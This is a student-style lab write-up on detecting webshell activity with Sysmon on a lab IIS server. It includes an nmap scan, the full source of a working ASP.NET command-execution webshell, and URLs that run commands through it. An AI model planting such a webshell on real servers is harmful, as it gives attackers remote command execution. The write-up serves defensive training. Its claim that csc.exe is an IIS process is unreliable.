## Lab Overview

In this hands-on lab, you will step into the role of a Threat Hunter tasked with detecting and analyzing malicious activity using Sysmon logs. The scenario centers around a compromised web server where an attacker uploads a WebShell and then leverages it to establish a PowerShell reverse shell. You will reconfigure Sysmon to improve visibility into process execution, file creation, and network connections, then correlate events to uncover attacker behaviors.
This lab mimics real-world intrusion tactics and shows how defenders can use endpoint telemetry to identify signs of web exploitation, lateral movement preparation, and persistence mechanisms.


## Task 1 - Reconfiguring Sysmon to Monitor Process Execution + File Execu

Made the following change to my sysmonconfig: 

![{5BAD4EC2-04FA-4C6B-8654-4622FF1C237A}](https://github.com/user-attachments/assets/48d913e7-8aba-4934-8152-ef28759ef875)

## Task 2 - Detecting WebShell Activity Using Sysmon

**Step 1:**

Ran the following nmap scan to check for open services and ports: 

```
nmap -p- -sC -sV -Pn -vvv 192.168.56.22 -oA SRV02_Report
```

**Step 2**

Then we found that SRV02 was running an IIS server on port 80 which has a basica file upload center: 

![{45F86824-9938-49A4-866A-5AD4D8CDE542}](https://github.com/user-attachments/assets/71a69990-414e-42dc-95d0-600058d331fd)

**Step 3:** 

We then uploaded a webshell to this service in the webshell was the following: 

```
<%@ Page Language="C#" Debug="false" Trace="false" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>

<script runat="server">
protected void Page_Load(object sender, EventArgs e)
{
    // Get the command from the URL query string (?cmd=whoami)
    string cmd = Request.QueryString["cmd"];

    // If command is not empty, execute it and return output
    if (!string.IsNullOrEmpty(cmd))
    {
        string output = ExecuteCmd(cmd);
        OutputResult(output);
   }
}

protected string ExecuteCmd(string arg)
{
    // Configure how the process (cmd.exe) will run
    ProcessStartInfo psi = new ProcessStartInfo();
    psi.FileName = "cmd.exe";             // Use Windows command shell
    psi.Arguments = "/c " + arg;          // /c means "run the command then exit"
    psi.RedirectStandardOutput = true;    // Capture the command output
    psi.UseShellExecute = false;          // Needed to redirect output

    // Start the process and capture the output
    using (Process p = Process.Start(psi))
    using (StreamReader stmrdr = p.StandardOutput)
    {
        string result = stmrdr.ReadToEnd();
        return result;
    }
}

protected void OutputResult(string result)
{
    // Send the output back to the browser in a readable format
    Response.Write("<pre>");
    Response.Write(Server.HtmlEncode(result)); // Encode to prevent HTML injection
    Response.Write("</pre>");
}
</script>
```

![{41E9DD2D-07DD-4E53-BCEB-01BF6ECBF6D0}](https://github.com/user-attachments/assets/b52914f2-3524-40f0-ab57-19780b8c6591)

**Step 4:**

We then ran a command through this webshell by running the following: 

```
http://192.168.56.22/upload/shell.aspx?cmd=whoami
```

Deliverable #2.1 - What user context was the web server running in? Provide a screenshot of the result with your explanation: 

![{21C910A9-F69E-498A-AEC9-892200235B0E}](https://github.com/user-attachments/assets/040af9b4-fb24-481f-a1e0-5e717ed2ec0d)

The user is running under the identity of the application pool. 

“An application pool identity allows you ro run an application pool under a unique account without having to create and manage domain or local accounts” -  https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities

**Step 5:** 

We want to create a directory called ‘tools’ which we usually would do by running the following: 

```
http://192.168.56.22/upload/shell.aspx?cmd=mkdir tools
```

But we did not have necessary permission in that file location to create a directory. So instead we sent it somewhere else where we did have permission: 

```
http://192.168.56.22/upload/shell.aspx?cmd=mkdir C:\Windows\Temp\tools
```

Then to check to make sure it went there: 

Deliverable #2.2 – Run the ‘dir’ command after creating the directory named tools to show proof that the execution was successful: 

```
http://192.168.56.22/upload/shell.aspx?cmd=dir C:\Windows\Temp\
```

![{68579995-BB66-4607-B833-400E0236AD7D}](https://github.com/user-attachments/assets/9258719c-3154-47ee-ad1f-139ff4dec626)

**Step 6:**

Let’s check our Sysmon results to make sure that we can hunt the threat actor’s activity and answer the questions below.

Deliverable #2.3 – Related to the webshell uploaded. What was the full path and name of the file created (Event ID 11): 

Path: C:\inetpub\wwwroot\upload

Name: shell.aspx

![{ADF2C1C5-2C9D-4D56-A4D7-4EB5A8566BF0}](https://github.com/user-attachments/assets/9d42d458-cbad-4a3b-8768-a6c79694c821)

Deliverable #2.4 – What process executed the command (Event ID 1)? Was it a known IIS process: 


The process was csc.exe. 

Yes it is a known IIS process. Csc.exe is the Visual C# Command-Line Compiler and is a tool included with the .NET Framework. It can be used by IIS when developing and deploying web applications. 

![{8570AED3-573A-4C94-BCBF-2A077E863EEF}](https://github.com/user-attachments/assets/10746002-b904-4a6c-a350-2159aedb94b0)

Deliverable #2.5 – Which user was associated with the file creation and process execution?

Process Execution user: 

![{A5888B62-3B1C-4A7B-B263-BB9FA3DA68C5}](https://github.com/user-attachments/assets/3c04ec01-273b-408a-a7be-ac05b6822870)

File Creation user: 

![{8ED1C011-B83E-4B73-8581-35F9610EAEEA}](https://github.com/user-attachments/assets/4e678163-ad47-4aac-a267-b35cf72accb1)

## Task 3 — Detecting PowerShell Backdoor Using Sysmon

**Step 1**: Reconfigure sysmon for detection

Modified my process creation and network connection ID’s to include the following: 

![{573B15CB-204E-4A8C-877E-33DA815A9387}](https://github.com/user-attachments/assets/7ad26e67-5a23-4bdd-bb7d-029fba295868)

Thenreapply

```
Sysmon64.exe -c sysmonconfig.xml
```




